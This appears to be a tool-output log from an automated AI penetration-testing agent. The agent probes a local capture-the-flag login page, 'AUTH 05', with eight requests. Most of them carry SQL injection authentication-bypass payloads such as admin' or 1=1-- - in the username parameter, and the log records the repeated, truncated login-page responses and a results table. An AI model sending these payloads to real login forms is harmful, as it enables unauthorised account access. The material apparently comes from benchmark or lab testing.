Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-2199649853.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 11 Dec 2026 09:08:53 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3173

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 05</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[ty

--- Request #5 ---
URL: http://127.0.0.1:32964/index.php?password=x&username=admin%27+or+1%3D1--+-
Path: /index.php?password=x&username=admin%27+or+1%3D1--+-
HTTPS: false
Status: 200
Size: 3173 bytes
Duration: 9ms
request #5 packet (preview):
GET /index.php?password=x&username=admin%27+or+1%3D1--+- HTTP/1.1
Host: 127.0.0.1:32964
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-1122958433.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 11 Dec 2026 09:08:53 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3173

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 05</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[ty

--- Request #6 ---
URL: http://127.0.0.1:32964/index.php?password=x&username=admin%22+or+%221%22%3D%221
Path: /index.php?password=x&username=admin%22+or+%221%22%3D%221
HTTPS: false
Status: 200
Size: 3173 bytes
Duration: 9ms
request #6 packet (preview):
GET /index.php?password=x&username=admin%22+or+%221%22%3D%221 HTTP/1.1
Host: 127.0.0.1:32964
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-1165380340.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 11 Dec 2026 09:08:53 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3173

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 05</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[ty

--- Request #7 ---
URL: http://127.0.0.1:32964/index.php?password=x&username=admin%27
Path: /index.php?password=x&username=admin%27
HTTPS: false
Status: 200
Size: 3173 bytes
Duration: 4ms
request #7 packet (preview):
GET /index.php?password=x&username=admin%27 HTTP/1.1
Host: 127.0.0.1:32964
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-92277174.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 11 Dec 2026 09:08:53 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3173

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 05</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[ty

--- Request #8 ---
URL: http://127.0.0.1:32964/index.php?password=&username=%271%27%3D%271
Path: /index.php?password=&username=%271%27%3D%271
HTTPS: false
Status: 200
Size: 3173 bytes
Duration: 7ms
request #8 packet (preview):
GET /index.php?password=&username=%271%27%3D%271 HTTP/1.1
Host: 127.0.0.1:32964
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-2076517133.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 11 Dec 2026 09:08:53 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3173

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 05</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[ty

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /index.php?password=test&username=test | 200 | 3173 | 7ms | 
2 | /index.php?password=x&username=admin | 200 | 3173 | 11ms | 
3 | /index.php?password=x&username=admin%27--+- | 200 | 3173 | 7ms | 
4 | /index.php?password=x&username=admin%27+or+%271%27%3D%271 | 200 | 3173 | 6ms | 
5 | /index.php?password=x&username=admin%27+or+1%3D1--+- | 200 | 3173 | 9ms | 
6 | /index.php?password=x&username=admin%22+or+%221%22%3D%221 | 200 | 3173 | 9ms | 
7 | /index.php?password=x&username=admin%27 | 200 | 3173 | 4ms | 
8 | /index.php?password=&username=%271%27%3D%271 | 200 | 3173 | 7ms | 

[info] multi-packet summary: requests=8, sent=8, responses=8, filtered=0, errors=0, status=map[200:8]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1473_session_20261211_dc333/task_react-http12700132964the_main_goal_o-3MrkXFRq/tool_calls/3_do_http_request/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1473_session_20261211_dc333/task_react-http12700132964the_main_goal_o-3MrkXFRq/tool_calls/3_do_http_request/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1473_session_20261211_dc333/task_react-http12700132964the_main_goal_o-3MrkXFRq/tool_calls/3_do_http_request/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1473_session_20261211_dc333/task_react-http12700132964the_main_goal_o-3MrkXFRq/tool_calls/3_do_http_request/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1473_session_20261211_dc333/task_react-http12700132964the_main_goal_o-3MrkXFRq/tool_calls/3_do_http_request/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1473_session_20261211_dc333/task_react-http12700132964the_main_goal_o-3MrkXFRq/tool_calls/3_do_http_request/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1473_session_20261211_dc333/task_react-http12700132964the_main_goal_o-3MrkXFRq/tool_calls/3_do_http_request/manifest.json)
